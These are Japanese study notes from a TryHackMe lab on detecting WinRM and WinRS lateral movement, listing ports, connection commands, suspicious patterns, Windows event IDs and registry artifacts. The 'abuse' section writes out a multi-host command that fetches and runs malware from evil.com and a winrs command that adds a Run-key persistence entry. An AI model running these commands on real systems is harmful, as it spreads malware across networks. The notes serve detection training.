# 横方向移動（WinRM, WinRS）の検出

https://tryhackme.com/room/winrmandwinrslateralmovementanalysis

## 基礎

| **ポート** | **トランスポート** | **備考** |
| :--- | :--- | :--- |
| 5985 | HTTP | デフォルトのトランスポート（HTTP経由でもメッセージレベルの暗号化が適用される） |
| 5986 | HTTPS | 暗号化されたトランスポート |

WinRMはカスタムポートでリッスンするように再構成できる点に注意。

### 設定方法

受信側の設定。

```ps
# 設定方法
Enable-PSRemoting -Force

# 信頼するホストを設定可能（Kerberos認証を使用する場合は必要ない）
Set-Item wsman:\localhost\Client\Trustedhosts -Value "*" -Force
```

### 接続方法

```ps
# WinRM 1対1対話型リモート接続（パスワード入力ダイアログが表示される）
Enter-PSSession -ComputerName THM-SQL-SRV -Credential tryhatmestudios\luke.sullivan
```

```ps
# WinRS（対話モード）
winrs -r:THM-SQL-SRV -u:tryhatmestudios\luke.sullivan -p:P@ssw0rd!123 "powershell"

# 非対話モード
winrs -r:THM-SQL-SRV -u:tryhatmestudios\luke.sullivan -p:P@ssw0rd!123 "hostname"
```

```ps
# １対多リモート処理
# -Credential を指定すると現在のユーザーとは別のユーザーで実行できる
Invoke-Command -ComputerName THM-SQL-SRV,THM-SHR-SRV -ScriptBlock {Get-WmiObject Win32_OperatingSystem | Select-Object CSName, Version, OSArchitecture}
```

### 正常な通信と不審な通信のパターン

| **パターン** | **正常** | **不審** |
| :--- | :--- | :--- |
| 送信元ホスト | IT部門のワークステーション、踏み台サーバー、自動化サーバー | 一般ユーザーのワークステーション、管理用途ではないサーバー |
| 宛先 | サーバー（管理対象のインフラ） | ワークステーション間の通信 |
| 時間帯 | 営業時間、メンテナンス時間帯 | 業務時間外、週末 |
| アカウント | IT管理者アカウント、サービスアカウント | IT部門以外のユーザー、初めて管理者権限を使用するアカウント |
| 頻度 | 定期的で一貫したパターン | 複数ホストへの突発的な大量接続 |

### 悪用の形

```ps
$targets = @("THM-HR-WS", "THM-SQL-SRV", "THM-WEB-SRV")
>> Invoke-Command -ComputerName $targets -ScriptBlock {
>>     Invoke-WebRequest -Uri "http://evil.com/malware.exe" -OutFile "C:\ProgramData\malware.exe"
>>     Start-Process "C:\ProgramData\malware.exe"
>> }
```

```ps
winrs -r:THM-SQL-SRV -u:tryhatmestudios\luke.sullivan -p:P@ssw0rd!123 "reg add HKLM\Software\Microsoft\Windows\CurrentVersion\Run /v Updater /t REG_SZ /d C:\ProgramData\malware.exe /f"
```

## イベントログ

| **送信元のログ** | **説明** | **宛先のログ** | **説明** |
| :--- | :--- | :--- | :--- |
| PowerShell/Operational 4104 | 実行されたコマンドの正確な内容 | Security 4624（Type 3） | 認証成功の記録（タイムスタンプ / LogonIDを含む） |
| Security 4648 | 接続先を指定した明示的な資格情報の使用 | Security 4672 | 特権アカウントであることの確認 |
| Sysmon 1 / Security 4688 | `winrs` のコマンドライン | Sysmon 1 / Security 4688 | 実行されたプロセスの親子関係 |
| WinRM/Operational 6 | 接続先へのWinRMセッション開始 | WinRM/Operational 91 | WinRMシェルの作成成功 |
| Sysmon 3 | IPアドレスとポートを含むネットワーク接続 | Sysmon 3 | 送信元IPアドレスとのネットワーク接続 |
| （なし） | 送信元側のイベントなし | PowerShell/Operational 53504 | `wsmprovhost.exe` 内部でPowerShell IPCリスナーが起動 |

- Invoke-Command / Enter-PSSession の場合、宛先では svchost.exe -> wsmprovhost.exe -> <実行したコマンド> のプロセスチェーンが生成される。
- winrs の場合、svchost.exe -> WinrsHost.exe -> cmd.exe -> <実行したコマンド>になる。
- 4624ログオンイベントはタイプ３。アカウントに管理者権限があるためにログに記録されるイベントID 4672の直後に発生する。（リモート管理ユーザーグループのメンバーを除く）
- ネットワーク接続イベント（Sysmon3）はデフォルトでは 5985/5986番ポート。

## アーティファクト

| **送信元の痕跡** | **説明** | **宛先の痕跡** | **説明** |
| :--- | :--- | :--- | :--- |
| ConsoleHost_history.txt | 入力されたPowerShellコマンドの正確な内容 | WSManSafeClientList | 接続してきた直近10件の送信元IPアドレス |
| Prefetch（WINRS.EXE、POWERSHELL.EXE） | `winrs` / PowerShellの実行記録とタイムスタンプ | Prefetch（WSMPROVHOST.EXE、WINRSHOST.EXE） | PS Remoting / `winrs` セッションを受信した記録 |
| TrustedHosts | NTLMを使用したWinRM接続用に設定された接続先 | （なし） | 宛先側には対応する痕跡なし |

### TrustedHostsレジストリキー

`*` 等が設定されている場合は危険信号。

```
HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\WSMAN\Client\trusted_hosts
```

### WSManSafeClientList

WinRM経由で接続した直近10個の送信元IPアドレス  

`0A 05 32 0A` -> `10.5.50.10` のように読む。

```
HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\WSMAN\SafeClientList\WSManSafeClientList
```

## 予防、緩和

https://tryhackme.com/room/winrmandwinrslateralmovementanalysis?taskNo=7&sharerId=674ed42e2374d1bc93db444c
